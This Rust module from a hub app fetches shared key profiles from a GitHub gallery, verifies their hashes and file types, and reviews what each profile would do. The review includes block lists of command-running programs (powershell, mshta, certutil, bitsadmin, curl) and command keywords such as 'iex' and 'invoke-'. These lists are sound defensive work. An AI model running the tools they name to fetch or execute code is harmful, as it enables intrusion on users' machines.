//! The profile gallery: profiles shared in a public GitHub repository
//! (`anglhuntr/MisterHUB-profiles`), browsed and added from Settings.
//!
//! The repository holds `index.json` (what's in it, each file's SHA-256) and one config file per
//! profile under `profiles/`. Nothing in it runs by being downloaded: a profile only does
//! something when its keys are pressed. Even so, before one is added Settings shows everything it
//! would do that reaches outside the hub ([`review`]): programs it starts, what it types, the
//! Run box, and the like, with anything risky marked.

use std::path::Path;
use std::sync::Mutex;
use std::time::{Duration, Instant};

use anyhow::{Context, bail};
use serde::Deserialize;
use serde_json::{Value as Json, json};
use sha2::{Digest, Sha256};

use super::doc;

/// Where the gallery is, unless `MISTERHUB_GALLERY` names another (a URL ending in `/`, or a
/// folder, for trying a gallery out before it's published).
const DEFAULT_ROOT: &str = "https://raw.githubusercontent.com/anglhuntr/MisterHUB-profiles/main/";
const MAX_INDEX: usize = 1 << 20;
const MAX_PROFILE: usize = 256 << 10;
const TIMEOUT: Duration = Duration::from_secs(20);
/// The index is asked for again after this long.
const FRESH: Duration = Duration::from_secs(600);

#[derive(Debug, Clone, Deserialize)]
struct Index {
    version: u32,
    profiles: Vec<Entry>,
}

#[derive(Debug, Clone, Deserialize)]
struct Entry {
    id: String,
    /// The profile's name, as in its file.
    name: String,
    title: String,
    about: String,
    file: String,
    sha256: String,
    #[serde(default)]
    apps: Vec<String>,
    #[serde(default)]
    icon: Option<String>,
    /// Whether someone has tried it with the app or game.
    #[serde(default)]
    tested: bool,
    #[serde(default)]
    group: Option<String>,
    /// `app` or `game`: which half of the gallery it's listed in.
    #[serde(default)]
    kind: Option<String>,
    /// Where its shortcuts come from.
    #[serde(default)]
    source: Option<String>,
    #[serde(default)]
    license: Option<String>,
    /// The sounds its keys play, which come with it.
    #[serde(default)]
    sounds: Vec<SoundFile>,
    /// Where the app's or game's own icon is, at whoever publishes it ([`good_logo`]).
    #[serde(default)]
    logo: Option<String>,
}

/// A sound that comes with a gallery profile: `sounds/<profile's id>/<name>` in the gallery, and
/// in the config's folder once it's added.
#[derive(Debug, Clone, Deserialize)]
struct SoundFile {
    name: String,
    size: usize,
    sha256: String,
}

/// How big one sound may be, and how many come with a profile.
const MAX_SOUND: usize = 1 << 20;
const MAX_SOUNDS: usize = 24;

static CACHE: Mutex<Option<(Instant, Index)>> = Mutex::new(None);

fn root() -> String {
    std::env::var("MISTERHUB_GALLERY").unwrap_or_else(|_| DEFAULT_ROOT.to_owned())
}

/// A file of the gallery, by its path inside it.
pub(super) fn fetch(rel: &str, max: usize) -> anyhow::Result<Vec<u8>> {
    let root = root();
    if root.starts_with("https://") {
        crate::http::get_bytes(&format!("{root}{rel}"), TIMEOUT, max)
    } else {
        let bytes = std::fs::read(Path::new(&root).join(rel))
            .with_context(|| format!("reading {rel} in {root}"))?;
        if bytes.len() > max {
            bail!("{rel} is too big");
        }
        Ok(bytes)
    }
}

fn good_id(id: &str) -> bool {
    (1..=48).contains(&id.len())
        && id
            .chars()
            .all(|c| c.is_ascii_lowercase() || c.is_ascii_digit() || c == '-')
}

fn index() -> anyhow::Result<Index> {
    let mut cache = CACHE.lock().unwrap_or_else(|e| e.into_inner());
    if let Some((at, idx)) = cache.as_ref()
        && at.elapsed() < FRESH
    {
        return Ok(idx.clone());
    }
    let idx: Index = serde_json::from_slice(&fetch("index.json", MAX_INDEX)?)
        .context("the gallery's index doesn't read")?;
    if idx.version != 1 {
        bail!("the gallery is newer than this MisterHUB: update MisterHUB to browse it");
    }
    for e in &idx.profiles {
        if !good_id(&e.id) || e.file != format!("profiles/{}.toml", e.id) {
            bail!(
                "the gallery's index lists a profile it shouldn't: {:?}",
                e.id
            );
        }
        if e.sounds.len() > MAX_SOUNDS
            || (e.sounds.iter()).any(|s| !good_sound(&s.name) || s.size > MAX_SOUND)
        {
            bail!(
                "the gallery's index lists sounds it shouldn't, for {:?}",
                e.id
            );
        }
    }
    *cache = Some((Instant::now(), idx.clone()));
    Ok(idx)
}

/// A sound's name in the gallery: plain, and one of the two kinds it takes.
fn good_sound(name: &str) -> bool {
    name.strip_suffix(".wav")
        .or_else(|| name.strip_suffix(".mp3"))
        .is_some_and(good_id)
}

/// Whether `bytes` are the kind of sound `name` says: nothing else gets in under that name.
fn is_sound(name: &str, bytes: &[u8]) -> bool {
    if name.ends_with(".wav") {
        bytes.len() > 44 && bytes.starts_with(b"RIFF") && &bytes[8..12] == b"WAVE"
    } else {
        // A tag, or an MPEG frame's first bits.
        bytes.starts_with(b"ID3")
            || matches!(bytes, [0xFF, b, ..] if b & 0xE0 == 0xE0 && b & 0x06 != 0)
    }
}

fn hex(bytes: &[u8]) -> String {
    Sha256::digest(bytes)
        .iter()
        .map(|b| format!("{b:02x}"))
        .collect()
}

fn sound(e: &Entry, s: &SoundFile) -> anyhow::Result<Vec<u8>> {
    let bytes = fetch(&format!("sounds/{}/{}", e.id, s.name), MAX_SOUND)?;
    if bytes.len() != s.size || !hex(&bytes).eq_ignore_ascii_case(s.sha256.trim()) {
        bail!(
            "{} isn't what the gallery's index says it is (it may be changing right now): try again in a minute",
            s.name
        );
    }
    if !is_sound(&s.name, &bytes) {
        bail!("{} isn't a sound", s.name);
    }
    Ok(bytes)
}

/// Get the sounds that come with profile `id` into the config's folder, `dir`. All of them are
/// checked before the first is written, and one that's there already stays as it is: it may have
/// been changed for another.
pub fn get_sounds(id: &str, dir: &Path) -> anyhow::Result<Json> {
    let idx = index()?;
    let e = idx
        .profiles
        .iter()
        .find(|e| e.id == id)
        .with_context(|| format!("the gallery has no profile {id:?}"))?;
    let to = dir.join("sounds").join(&e.id);
    let missing: Vec<_> = e
        .sounds
        .iter()
        .filter(|s| !to.join(&s.name).exists())
        .map(|s| Ok((s, sound(e, s)?)))
        .collect::<anyhow::Result<_>>()?;
    if !missing.is_empty() {
        std::fs::create_dir_all(&to).with_context(|| format!("making {}", to.display()))?;
    }
    for (s, bytes) in &missing {
        let part = to.join(format!("{}.part", s.name));
        std::fs::write(&part, bytes)
            .and_then(|()| std::fs::rename(&part, to.join(&s.name)))
            .with_context(|| format!("saving {}", s.name))?;
    }
    Ok(json!(missing.len()))
}

/// Where logos may come from: the stores that show an app or game with it, GitHub, for
/// open-source apps, and Wikimedia. The gallery itself holds none, only where each one is.
const LOGO_HOSTS: [&str; 7] = [
    "https://shared.akamai.steamstatic.com/community_assets/images/apps/",
    "https://store-images.s-microsoft.com/image/",
    "https://images-eds-ssl.xboxlive.com/image?",
    "https://is1-ssl.mzstatic.com/image/thumb/",
    "https://thumb.wikimedia.org/wikipedia/commons/",
    "https://upload.wikimedia.org/wikipedia/commons/",
    "https://raw.githubusercontent.com/",
];
const MAX_LOGO: usize = 2 << 20;

fn good_logo(url: &str) -> bool {
    url.len() <= 400
        && !url.contains("/..")
        && (url.bytes()).all(|b| b.is_ascii_alphanumeric() || b"-._~:/?&=%".contains(&b))
        && LOGO_HOSTS.iter().any(|h| url.starts_with(h))
}

/// The kind of picture `bytes` are, by how they begin: only the kinds logos come in.
fn picture(bytes: &[u8]) -> Option<&'static str> {
    match bytes {
        [0x89, b'P', b'N', b'G', ..] => Some("image/png"),
        [0xFF, 0xD8, 0xFF, ..] => Some("image/jpeg"),
        [0, 0, 1, 0, ..] => Some("image/x-icon"),
        [
            b'R',
            b'I',
            b'F',
            b'F',
            _,
            _,
            _,
            _,
            b'W',
            b'E',
            b'B',
            b'P',
            ..,
        ] => Some("image/webp"),
        _ => None,
    }
}

/// The logo of what profile `id` is for, as a `data:` URL, or null when it has none. It's kept
/// in `folder`, so its store is asked only once.
pub fn logo(id: &str, folder: Option<&Path>) -> anyhow::Result<Json> {
    let idx = index()?;
    let Some(url) = (idx.profiles.iter().find(|e| e.id == id))
        .and_then(|e| e.logo.as_deref())
        .filter(|u| good_logo(u))
    else {
        return Ok(Json::Null);
    };
    let kept = folder.map(|f| f.join(hex(url.as_bytes())));
    let shown = |bytes: &[u8]| {
        picture(bytes)
            .map(|kind| json!(format!("data:{kind};base64,{}", crate::obs::base64(bytes))))
    };
    if let Some(j) = (kept.as_ref())
        .and_then(|k| std::fs::read(k).ok())
        .and_then(|b| shown(&b))
    {
        return Ok(j);
    }
    let bytes = crate::http::get_bytes(url, TIMEOUT, MAX_LOGO)?;
    let j = shown(&bytes).context("that isn't a picture")?;
    // Not kept, it's only asked for again next time.
    if let (Some(k), Some(f)) = (kept, folder) {
        let part = k.with_extension(format!("{}.part", std::process::id()));
        let _ = std::fs::create_dir_all(f)
            .and_then(|()| std::fs::write(&part, &bytes))
            .and_then(|()| std::fs::rename(&part, &k));
    }
    Ok(j)
}

/// What the gallery has, for Settings to list.
pub fn list() -> anyhow::Result<Json> {
    let idx = index()?;
    Ok(Json::Array(
        idx.profiles
            .iter()
            .map(|e| {
                json!({
                    "id": e.id, "name": e.name, "title": e.title, "about": e.about,
                    "apps": e.apps, "icon": e.icon, "tested": e.tested, "group": e.group, "kind": e.kind,
                    "source": e.source, "license": e.license,
                    "logo": e.logo.as_deref().is_some_and(good_logo),
                })
            })
            .collect(),
    ))
}

/// One profile's config, checked against the index's SHA-256.
fn profile_text(e: &Entry) -> anyhow::Result<String> {
    let bytes = fetch(&e.file, MAX_PROFILE)?;
    if !hex(&bytes).eq_ignore_ascii_case(e.sha256.trim()) {
        bail!(
            "“{}” isn't what the gallery's index says it is (it may be changing right now): try again in a minute",
            e.title
        );
    }
    String::from_utf8(bytes).context("the profile isn't text")
}

/// A profile from the gallery, ready to add: the profile as Settings edits it, the profiles it's
/// built on that the gallery has too, and what it would do ([`review`]).
pub fn get(id: &str) -> anyhow::Result<Json> {
    let idx = index()?;
    let find = |id: &str| idx.profiles.iter().find(|e| e.id == id);
    let e = find(id).with_context(|| format!("the gallery has no profile {id:?}"))?;
    let text = profile_text(e)?;
    let mut chain = vec![text];
    // Built on another gallery profile (or on Base, which MisterHUB has built in).
    let mut bases = Vec::new();
    let mut base = base_of(&chain[0])?;
    while let Some(b) = base.take() {
        if b == "Base" || bases.len() >= 3 {
            break;
        }
        let Some(be) = idx.profiles.iter().find(|x| x.name == b) else {
            bail!(
                "“{}” is built on “{b}”, which the gallery doesn't have",
                e.title
            );
        };
        let t = profile_text(be)?;
        base = base_of(&t)?;
        bases.push(be.clone());
        chain.push(t);
    }
    // Every file must read as MisterHUB reads a config, with what it's built on before it.
    let mut whole = String::new();
    if chain
        .iter()
        .any(|t| base_of(t).ok().flatten().as_deref() == Some("Base"))
    {
        whole.push_str(super::base::BASE);
        whole.push('\n');
    }
    for t in chain.iter().rev() {
        whole.push_str(t);
        whole.push('\n');
    }
    crate::config::Config::parse(&whole)
        .with_context(|| format!("“{}” doesn't read as a MisterHUB profile", e.title))?;

    let mut notes = Vec::new();
    let mut profiles = Vec::new();
    for t in &chain {
        let mut p = one_profile(t)?;
        let dropped = drop_pictures(&mut p);
        if dropped > 0 {
            notes.push(format!(
                "{} picture{} left out: the gallery shares no pictures.",
                dropped,
                if dropped == 1 { " was" } else { "s were" }
            ));
        }
        profiles.push(p);
    }
    let mut what = review(&profiles);
    if !e.sounds.is_empty() {
        // Told once, not key by key; one that doesn't come with it is still told of.
        let come: Vec<String> = (e.sounds.iter())
            .map(|s| format!("sounds/{}/{}", e.id, s.name))
            .collect();
        what.retain(|r| !come.iter().any(|c| r["text"] == plays(c)));
        push(&mut what, "note", comes_with(&e.sounds));
    }
    Ok(json!({
        "id": e.id, "title": e.title, "about": e.about, "tested": e.tested, "source": e.source,
        "license": e.license, "sounds": e.sounds.len(),
        "profile": profiles[0],
        "bases": profiles[1..],
        "review": what,
        "notes": notes,
    }))
}

/// The `base` a profile file's profile is built on.
fn base_of(text: &str) -> anyhow::Result<Option<String>> {
    let t: toml::Table = toml::from_str(text).context("the profile doesn't read")?;
    Ok(t.get("profiles")
        .and_then(|p| p.as_array())
        .and_then(|a| a.first())
        .and_then(|p| p.get("base"))
        .and_then(|b| b.as_str())
        .map(str::to_owned))
}

/// The one profile a gallery file holds, as Settings edits profiles. A file with anything else
/// in it (settings for the whole of MisterHUB) is refused.
fn one_profile(text: &str) -> anyhow::Result<Json> {
    let t: toml::Table = toml::from_str(text).context("the profile doesn't read")?;
    if t.keys().any(|k| k != "profiles") {
        bail!("a gallery file may hold only a profile");
    }
    let j = doc::to_json(text)?;
    let list = j["profiles"].as_array().context("no profile in it")?;
    if list.len() != 1 {
        bail!("a gallery file holds one profile");
    }
    Ok(list[0].clone())
}

/// Leave out pictures: a gallery profile can't bring them, and a path would point at someone
/// else's files. Returns how many.
fn drop_pictures(v: &mut Json) -> usize {
    let mut n = 0;
    match v {
        Json::Object(m) => {
            if m.remove("image").is_some() {
                n += 1;
            }
            let file_screen = m
                .get("screen")
                .and_then(|s| s.as_str())
                .is_some_and(|s| s.contains(['.', '/', '\\']));
            if file_screen {
                m.remove("screen");
                n += 1;
            }
            if m.remove("scene").is_some() {
                n += 1;
            }
            let own_icon = (m.get("icon"))
                .and_then(|s| s.as_str())
                .is_some_and(|s| s.trim_start().starts_with(crate::icons::PICTURE));
            if own_icon {
                m.remove("icon");
                n += 1;
            }
            // An app's icon by its path: a name (an installed app's id) is fine.
            let icon_path = m
                .get("app_icon")
                .and_then(|s| s.as_str())
                .is_some_and(|s| s.contains(['/', '\\', ':']));
            if icon_path {
                m.remove("app_icon");
            }
            for x in m.values_mut() {
                n += drop_pictures(x);
            }
        }
        Json::Array(a) => {
            for x in a {
                n += drop_pictures(x);
            }
        }
        _ => {}
    }
    n
}

/// Programs that run commands or scripts given to them: a key that starts one could do anything.
const RUNS_ANYTHING: &[&str] = &[
    "cmd",
    "powershell",
    "pwsh",
    "wscript",
    "cscript",
    "mshta",
    "rundll32",
    "regsvr32",
    "msiexec",
    "bitsadmin",
    "certutil",
    "curl",
    "wget",
    "bash",
    "wsl",
    "python",
    "pythonw",
    "py",
    "node",
    "reg",
    "regedit",
    "schtasks",
    "sc",
    "net",
    "conhost",
    "wt",
    "forfiles",
    "installutil",
    "msbuild",
    "wmic",
    "cmstp",
    "hh",
    "mmc",
    "control",
    "pcalua",
    "sh",
    "zsh",
    "osascript",
    "perl",
    "ruby",
    "ssh",
    "scp",
    "sftp",
    "winget",
    "choco",
    "scoop",
    "msdt",
    "odbcconf",
    "java",
    "javaw",
    "dotnet",
    "php",
];

/// Everything `profiles` would do outside the hub, one line each: `{ "level": "danger" |
/// "note", "text": ... }`. Keys, media, volume and the like stay off the list.
pub fn review(profiles: &[Json]) -> Vec<Json> {
    let mut out = Vec::new();
    let mut apart = Apart::default();
    for p in profiles {
        review_one(p, &mut out);
        apart.look(p);
    }
    // Each is ordinary by itself; one after the other they do what a macro is flagged for.
    if apart.opens && apart.types {
        push(
            &mut out,
            "danger",
            "One control opens the Run box or Windows search and another types text: used one \
             after the other, they could run what's typed."
                .to_owned(),
        );
    }
    // What matters most is read first, however much else there is.
    out.sort_by_key(|x| x["level"] != "danger");
    out
}

/// Whether some control leaves the Run box or Windows search open, and whether some control
/// types without opening it itself (a macro that does both is flagged by [`review_macro`]).
#[derive(Default)]
struct Apart {
    opens: bool,
    types: bool,
}

impl Apart {
    fn look(&mut self, v: &Json) {
        match v {
            Json::Object(m) => {
                if combo(v).is_some_and(|k| opens_run_box(&k)) {
                    self.opens = true;
                }
                for (k, x) in m {
                    match (k.as_str(), x) {
                        ("text", Json::String(_)) => self.types = true,
                        ("macro", Json::Array(steps)) => {
                            let mut opened = false;
                            for s in macro_steps(steps) {
                                opened |= s.opens;
                                self.types |= !opened && s.step["text"].is_string();
                            }
                            self.opens |= opened;
                        }
                        _ => self.look(x),
                    }
                }
            }
            Json::Array(a) => a.iter().for_each(|x| self.look(x)),
            _ => {}
        }
    }
}

/// The keys an action presses. Combos are compared by these, so `super+r`, `Win + R` and
/// `meta+r` are all seen.
fn combo(action: &Json) -> Option<Vec<enigo::Key>> {
    [
        &action["keys"],
        &action["game_keys"],
        &action["hold_keys"],
        &action["app_keys"]["keys"],
    ]
    .iter()
    .find_map(|k| k.as_str())
    .and_then(|k| crate::actions::parse_combo(k).ok())
}

/// A step a macro may come to.
struct Reached<'a> {
    step: &'a Json,
    /// What it presses, if that's keys.
    keys: Option<Vec<enigo::Key>>,
    /// Whether those open the Run box: alone, or along with what steps before may hold down.
    opens: bool,
    /// Whether it only runs with some app in front, so nothing after can count on it.
    maybe: bool,
}

/// What a macro may hold down at some point: each of these is one way it can have gone. Only the
/// keys that [`opens_run_box`] looks at are in them, so there are never many.
type Held = std::collections::BTreeSet<Vec<char>>;

/// Everything the macro of `steps` may do, in order. A step that depends on the app in front
/// could be any of its actions, or none, so all of them are in the list, and so are the steps of
/// a macro inside it.
fn macro_steps(steps: &[Json]) -> Vec<Reached<'_>> {
    let mut out = Vec::new();
    macro_steps_from(
        steps,
        Held::from([Vec::new()]),
        &mut Held::new(),
        false,
        &mut out,
    );
    out
}

/// `held`, or with `more` down as well.
fn and_held(held: &Held, more: &[char]) -> Held {
    let with = held.iter().map(|down| {
        let mut down = [down, more].concat();
        // In one order, Ctrl, Shift, Alt and Windows first.
        down.sort_unstable();
        down.dedup();
        down
    });
    with.collect()
}

/// Add what `steps` may do to `out`, where `held` is what may be held down as they begin. Gives
/// what may be as they end. In `talk` is what sounds may hold down: for as long as they play,
/// whatever the macro lets go of.
fn macro_steps_from<'a>(
    steps: impl IntoIterator<Item = &'a Json>,
    mut held: Held,
    talk: &mut Held,
    maybe: bool,
    out: &mut Vec<Reached<'a>>,
) -> Held {
    for step in steps {
        if let Some(apps) = step["by_app"].as_object() {
            let before = held.clone();
            for action in apps.values() {
                held.extend(macro_steps_from([action], before.clone(), talk, true, out));
            }
            continue;
        }
        if let Some(inner) = step["macro"].as_array() {
            // Whether it would begin with nothing held isn't counted on, either way.
            let mut before = held.clone();
            before.insert(Vec::new());
            held.extend(macro_steps_from(inner, before, talk, maybe, out));
            continue;
        }
        let keys = combo(step);
        let opens = keys.as_ref().is_some_and(|keys| {
            opens_run_box(keys)
                || held.iter().any(|down| {
                    let down = down.iter().map(|&c| counted_key(c));
                    opens_run_box(&down.chain(keys.iter().copied()).collect::<Vec<_>>())
                })
        });
        if !step["let_go"].is_null() {
            held = talk.clone();
            held.insert(Vec::new());
        } else if let (Some(keys), true) = (&keys, step["hold_keys"].is_string()) {
            held = and_held(&held, &all_counted(keys));
        } else if let Some(Ok(keys)) =
            (step["sound"]["push_to_talk"].as_str()).map(crate::actions::parse_combo)
        {
            let keys = all_counted(&keys);
            talk.extend(and_held(talk, &keys));
            talk.insert(keys);
            held.extend(
                talk.iter()
                    .flat_map(|t| and_held(&held, t))
                    .collect::<Held>(),
            );
        }
        out.push(Reached {
            step,
            keys,
            opens,
            maybe,
        });
    }
    held
}

/// A key that [`opens_run_box`] looks at, as [`Held`] keeps it.
fn counted(k: enigo::Key) -> Option<char> {
    use enigo::Key;
    Some(match k {
        Key::Control => '0',
        Key::Shift => '1',
        Key::Alt => '2',
        Key::Meta => '3',
        Key::Escape => '4',
        // By any letter it may be, on a keyboard that isn't Latin.
        Key::Unicode(c) if starts_with_windows(c) => 'r',
        _ => return None,
    })
}

fn all_counted(keys: &[enigo::Key]) -> Vec<char> {
    keys.iter().filter_map(|&k| counted(k)).collect()
}

/// Whether the Windows key and `c` open the Run box, Windows' search or the menu that has them.
/// Which key a letter that isn't Latin is on depends on the keyboard: on a Russian one, R is on
/// the same key as К. So any may be.
fn starts_with_windows(c: char) -> bool {
    "qrsx".contains(c.to_ascii_lowercase()) || !c.is_ascii()
}

/// The key that [`counted`] keeps as `c`.
fn counted_key(c: char) -> enigo::Key {
    use enigo::Key;
    match c {
        '0' => Key::Control,
        '1' => Key::Shift,
        '2' => Key::Alt,
        '3' => Key::Meta,
        '4' => Key::Escape,
        c => Key::Unicode(c),
    }
}

/// Whether `keys`, pressed in this order, open the Run box, the Start menu or Windows' search.
/// Windows acts as each goes down, by the Ctrl, Shift, Alt and Windows keys down by then.
fn opens_run_box(keys: &[enigo::Key]) -> bool {
    use enigo::Key;
    let mut with: Vec<Key> = Vec::new();
    for &k in keys {
        match k {
            Key::Control | Key::Shift | Key::Alt | Key::Meta => {
                if !with.contains(&k) {
                    with.push(k);
                }
            }
            // Ctrl+Esc opens the Start menu, as the Windows key does.
            Key::Escape if with == [Key::Control] => return true,
            Key::Unicode(c) if with == [Key::Meta] && starts_with_windows(c) => return true,
            _ => {}
        }
    }
    // Whatever the order, those keys and no others count, and so does the Windows key alone.
    let start = keys.len() == 2 && keys.contains(&Key::Control) && keys.contains(&Key::Escape);
    start
        || keys.contains(&Key::Meta)
            && keys.iter().all(|k| match k {
                Key::Meta => true,
                Key::Unicode(c) => starts_with_windows(*c),
                _ => false,
            })
}

fn review_one(p: &Json, out: &mut Vec<Json>) {
    let name = p["name"].as_str().unwrap_or("?");
    if let Some(apps) = p["apps"].as_array()
        && !apps.is_empty()
    {
        let list: Vec<&str> = apps.iter().filter_map(|a| a.as_str()).collect();
        push(
            out,
            "note",
            format!(
                "“{}” turns on by itself for {}.",
                plainly(name),
                plainly(&list.join(", "))
            ),
        );
    }
    walk(p, out);
}

fn push(out: &mut Vec<Json>, level: &str, text: String) {
    let item = json!({ "level": level, "text": text });
    if !out.contains(&item) {
        out.push(item);
    }
}

fn walk(v: &Json, out: &mut Vec<Json>) {
    match v {
        Json::Object(m) => {
            for (k, x) in m {
                match (k.as_str(), x) {
                    // Its keys are apps' names, whatever they are ("discord", "run"), and never
                    // say what is done there: each value does.
                    ("by_app", Json::Object(apps)) => {
                        for action in apps.values() {
                            walk(action, out);
                        }
                    }
                    ("run", run) => review_run(run, out),
                    ("text", Json::String(t)) => {
                        let shown = plainly(t);
                        if t.contains(['\n', '\r']) && looks_like_a_command(t) {
                            push(
                                out,
                                "danger",
                                format!("Types a command and presses Enter: “{shown}”."),
                            );
                        } else {
                            push(out, "note", format!("Types “{shown}”."));
                        }
                    }
                    ("macro", Json::Array(steps)) => {
                        review_macro(steps, out);
                        walk(x, out);
                    }
                    ("home_assistant", Json::Object(c)) => {
                        let service = c.get("service").and_then(|s| s.as_str()).unwrap_or("?");
                        let entity = c.get("entity").and_then(|s| s.as_str()).unwrap_or("");
                        let mut what = plainly(format!("{service} {entity}").trim());
                        // What else it's told: that can name other devices, too.
                        if let Some(data) = c.get("data").filter(|d| !is_empty(d)) {
                            what = format!("{what}, with {}", plainly(&data.to_string()));
                        }
                        push(out, "note", format!("Asks Home Assistant to {what}."));
                    }
                    ("app_keys", k) => {
                        let part = |f: &str| plainly(k[f].as_str().unwrap_or("?"));
                        push(
                            out,
                            "note",
                            format!(
                                "Presses {} in {}, even while another app is in front.",
                                part("keys"),
                                part("app")
                            ),
                        );
                    }
                    ("midi", _) => push(
                        out,
                        "note",
                        "Sends MIDI to music programs and devices.".to_owned(),
                    ),
                    ("output" | "input", Json::String(d)) => push(
                        out,
                        "note",
                        format!(
                            "Switches Windows to another {} ({}).",
                            if k == "output" {
                                "speaker or headphones"
                            } else {
                                "microphone"
                            },
                            plainly(d)
                        ),
                    ),
                    ("sets", Json::Object(s)) if s.contains_key("light") => push(
                        out,
                        "note",
                        format!(
                            "A slider sets the Home Assistant light {}.",
                            plainly(s["light"].as_str().unwrap_or("?"))
                        ),
                    ),
                    ("close", c) => review_close(c, out),
                    ("monitor_input", _) => push(
                        out,
                        "note",
                        "Switches a monitor to another of its inputs.".to_owned(),
                    ),
                    ("sound", s) => review_sound(s, out),
                    ("obs", _) => push(
                        out,
                        "note",
                        "Controls OBS (scenes, sources, recording or streaming).".to_owned(),
                    ),
                    ("streamlabs", _) => push(
                        out,
                        "note",
                        "Controls Streamlabs Desktop (scenes, sources, recording or streaming)."
                            .to_owned(),
                    ),
                    ("twitch", what) => review_twitch(what, out),
                    ("discord", _) => push(
                        out,
                        "note",
                        "Controls your voice in Discord (mute, or which channel you're in)."
                            .to_owned(),
                    ),
                    ("claude", what) => push(
                        out,
                        "note",
                        if what == "open" {
                            "Opens your Claude Code sessions' windows."
                        } else {
                            "Answers what Claude Code asks to do."
                        }
                        .to_owned(),
                    ),
                    ("plugin", Json::Object(pl)) => {
                        if let Some(a) = pl.get("action").and_then(|a| a.as_str()) {
                            push(
                                out,
                                "note",
                                format!(
                                    "Uses the Stream Deck plugin action {}, which needs that plugin installed.",
                                    plainly(a)
                                ),
                            );
                        }
                    }
                    _ => walk(x, out),
                }
            }
        }
        Json::Array(a) => a.iter().for_each(|x| walk(x, out)),
        _ => {}
    }
}

fn is_empty(v: &Json) -> bool {
    v.is_null()
        || v.as_object().is_some_and(serde_json::Map::is_empty)
        || v.as_array().is_some_and(Vec::is_empty)
}

/// The most of a plugin action's settings that's shown.
const SETTINGS_SHOWN: usize = 600;

/// What the uses of plugin actions in `profiles` are told, each by its id: a plugin may run what
/// its settings say.
pub fn review_settings(profiles: &[Json], settings: &[(String, Json)]) -> Vec<Json> {
    fn action_of<'a>(v: &'a Json, id: &str) -> Option<&'a str> {
        match v {
            Json::Object(m) => (m.get("plugin"))
                .filter(|p| p["id"] == id)
                .and_then(|p| p["action"].as_str())
                .or_else(|| m.values().find_map(|x| action_of(x, id))),
            Json::Array(a) => a.iter().find_map(|x| action_of(x, id)),
            _ => None,
        }
    }
    let mut out = Vec::new();
    for (id, s) in settings {
        let all = plainly(&s.to_string());
        let mut shown: String = all.chars().take(SETTINGS_SHOWN).collect();
        let more = all.chars().count().saturating_sub(SETTINGS_SHOWN);
        if more > 0 {
            shown.push_str(&format!("… and {more} characters more"));
        }
        let action = profiles.iter().find_map(|p| action_of(p, id));
        let risky = looks_like_a_command(&all) || strings(s).any(crate::config::is_network_path);
        push(
            &mut out,
            if risky { "danger" } else { "note" },
            format!(
                "Gives the plugin action {} these settings: {shown}",
                plainly(action.unwrap_or("?"))
            ),
        );
    }
    out
}

/// Every piece of text in `v`.
fn strings(v: &Json) -> Box<dyn Iterator<Item = &str> + '_> {
    match v {
        Json::String(s) => Box::new(std::iter::once(s.as_str())),
        Json::Array(a) => Box::new(a.iter().flat_map(strings)),
        Json::Object(m) => Box::new(m.values().flat_map(strings)),
        _ => Box::new(std::iter::empty()),
    }
}

/// What others see on your Twitch channel is said in full.
fn review_twitch(what: &Json, out: &mut Vec<Json>) {
    let said = |k: &str| what[k].as_str().map(plainly);
    let text = if let Some(t) = said("say") {
        format!("Says “{t}” in your Twitch chat.")
    } else if let Some(t) = said("title") {
        format!("Changes your Twitch stream’s title to “{t}”.")
    } else if what["ad"].is_number() {
        "Plays ads on your Twitch channel.".to_owned()
    } else if what == "clear_chat" {
        "Clears your Twitch chat.".to_owned()
    } else {
        "Controls your Twitch channel (clips, markers or chat modes).".to_owned()
    };
    push(out, "note", text);
}

/// Opening the Run box (or Windows' search) and typing into it runs whatever is typed; so does
/// typing a command and pressing Enter wherever the typing lands. Once a macro has opened it,
/// the rest of the macro counts as going there: no step in between shows that it closed.
fn review_macro(steps: &[Json], out: &mut Vec<Json>) {
    use enigo::Key;
    let mut opened = false;
    // Everything typed since the last Enter, or since the Run box opened.
    let mut typed = String::new();
    for s in macro_steps(steps) {
        if let Some(keys) = s.keys {
            if s.opens {
                opened = true;
                typed.clear();
            } else if opened
                && typed.is_empty()
                && (keys.contains(&Key::Return) || keys.contains(&Key::Space))
            {
                // It runs what was typed there last, pasted, or pressed key by key.
                push(
                    out,
                    "danger",
                    "Opens the Run box or Windows search and runs what's in it.".to_owned(),
                );
            } else if keys.contains(&Key::Return) {
                if looks_like_a_command(&typed) {
                    push(
                        out,
                        "danger",
                        format!("Types a command and presses Enter: “{}”.", plainly(&typed)),
                    );
                }
                // An Enter for some other app starts nothing over.
                if !s.maybe {
                    typed.clear();
                }
            }
        } else if let Some(text) = s.step["text"].as_str() {
            if opened {
                push(
                    out,
                    "danger",
                    format!(
                        "Opens the Run box or Windows search and types “{}” into it.",
                        plainly(text)
                    ),
                );
            }
            typed.push_str(text);
        }
    }
}

/// `t` as the review shows it: all of it, with what can't be seen, or could make the rest read
/// as something else (text running backwards), shown as a sign.
fn plainly(t: &str) -> String {
    t.replace("\r\n", "\n")
        .chars()
        .map(|c| match c {
            '\n' | '\r' => '⏎',
            '\t' => '⇥',
            '\u{200b}'..='\u{200f}'
            | '\u{202a}'..='\u{202e}'
            | '\u{2060}'..='\u{2069}'
            | '\u{feff}' => '�',
            c if c.is_control() => '�',
            c => c,
        })
        .collect()
}

fn looks_like_a_command(t: &str) -> bool {
    let t = t.to_ascii_lowercase();
    [
        "powershell",
        "pwsh",
        "cmd",
        "curl",
        "wget",
        "iex",
        "invoke-",
        "http://",
        "https://",
        "start ",
        "del ",
        "rm ",
        "format ",
        "reg ",
        "net ",
        "bitsadmin",
        "certutil",
        "mshta",
        "msiexec",
        "rundll32",
        "regsvr32",
        "wscript",
        "cscript",
        "schtasks",
        "winget",
        "python",
        "ssh ",
        "sudo ",
        ".exe",
        "&&",
        "|",
    ]
    .iter()
    .any(|w| t.contains(w))
}

fn review_close(c: &Json, out: &mut Vec<Json>) {
    let Some(app) = c.as_str().or_else(|| c["app"].as_str()) else {
        return;
    };
    let app = if app == crate::config::CloseApp::IN_FRONT {
        "the app in front"
    } else {
        &plainly(app)
    };
    if c["force"].as_bool() == Some(true) {
        push(
            out,
            "danger",
            format!("Force-quits {app}: anything unsaved there is lost."),
        );
    } else {
        push(out, "note", format!("Closes {app}."));
    }
}

/// How many sounds come with a profile, as the review says it.
fn comes_with(sounds: &[SoundFile]) -> String {
    let mb = sounds.iter().map(|s| s.size).sum::<usize>() as f64 / f64::from(1 << 20);
    let mb = mb.max(0.1);
    match sounds.len() {
        1 => format!("Comes with a sound ({mb:.1} MB), kept in MisterHUB’s sounds folder."),
        n => format!("Comes with {n} sounds ({mb:.1} MB), kept in MisterHUB’s sounds folder."),
    }
}

